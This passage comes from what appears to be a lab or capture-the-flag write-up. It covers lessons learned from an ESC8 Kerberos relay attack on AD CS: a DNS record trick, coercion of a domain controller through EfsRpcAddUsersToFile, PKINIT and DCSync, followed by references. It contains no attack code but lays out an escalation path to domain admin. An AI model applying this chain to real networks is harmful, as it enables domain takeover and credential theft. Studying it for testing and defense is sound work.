2. **`(NTLM:False)` is a constraint, not a dead end** — The instinct on seeing NTLM disabled is "no relay, move on." But ESC8 doesn't *require* NTLM — it requires a **relayable authentication**, and Kerberos is relayable too when you trick the victim into using a CTI name that points at you. Understanding *why* the classic path was blocked is what pointed to the Kerberos-relay variant.

3. **ESC8 turns a DC into a certificate printer** — Web enrollment without EPA is the whole bug. A certificate for the DC machine account is domain admin: PKINIT gives a TGT, and the machine account's NT hash plus `DS-Replication` rights give DCSync. AD CS misconfigurations are quiet and devastating.

4. **The DNS trick is the clever bit** — The `<NETBIOS>` + CTI-blob record is what lets the victim compute a *valid SPN for itself* while connecting to *us*. It only works if you use the real NetBIOS prefix and wait for DNS propagation — a wrong name or a premature coercion just yields `BAD_NETPATH`.

5. **Low-priv coercion needs the right RPC call** — The textbook `EfsRpcOpenFileRaw` is admin-only on patched DCs. `coerce_plus` walking every MS-EFSRPC opnum and landing on `EfsRpcAddUsersToFile` is why a plain `Authenticated Users` account could still force the DC to authenticate.

6. **Chain small, verifiable steps** — Every stage here is confirmable before moving on: `dig +short` proves the DNS record points at us, the relay log proves we caught the AP-REQ, `certipy auth` proves PKINIT works, and the `DC-JPQ225$` hash matches in both the PKINIT output and the DCSync dump. Validating each link keeps a multi-tool chain from silently breaking.

---

## 8. References

- [transilienceai — ADCS ESC8 Kerberos Relay scenario](https://github.com/transilienceai/communitytools/blob/main/skills/system/reference/scenarios/ad/adcs-esc8-kerb-relay.md)
- [HackTricks — AD CS ESC8 (Web Enrollment relay)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.html)
- [HackTricks — PetitPotam / coercing authentication](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/petitpotam.html)
- [Certipy — AD CS attack toolkit](https://github.com/ly4k/Certipy)
- [bloodyAD — AD privilege escalation framework](https://github.com/CravateRouge/bloodyAD)
- [MITRE ATT&CK — T1557.001 (LLMNR/NBT-NS Poisoning and SMB Relay)](https://attack.mitre.org/techniques/T1557/001/)
- [MITRE ATT&CK — T1649 (Steal or Forge Authentication Certificates)](https://attack.mitre.org/techniques/T1649/)
- [MITRE ATT&CK — T1003.006 (OS Credential Dumping: DCSync)](https://attack.mitre.org/techniques/T1003/006/)
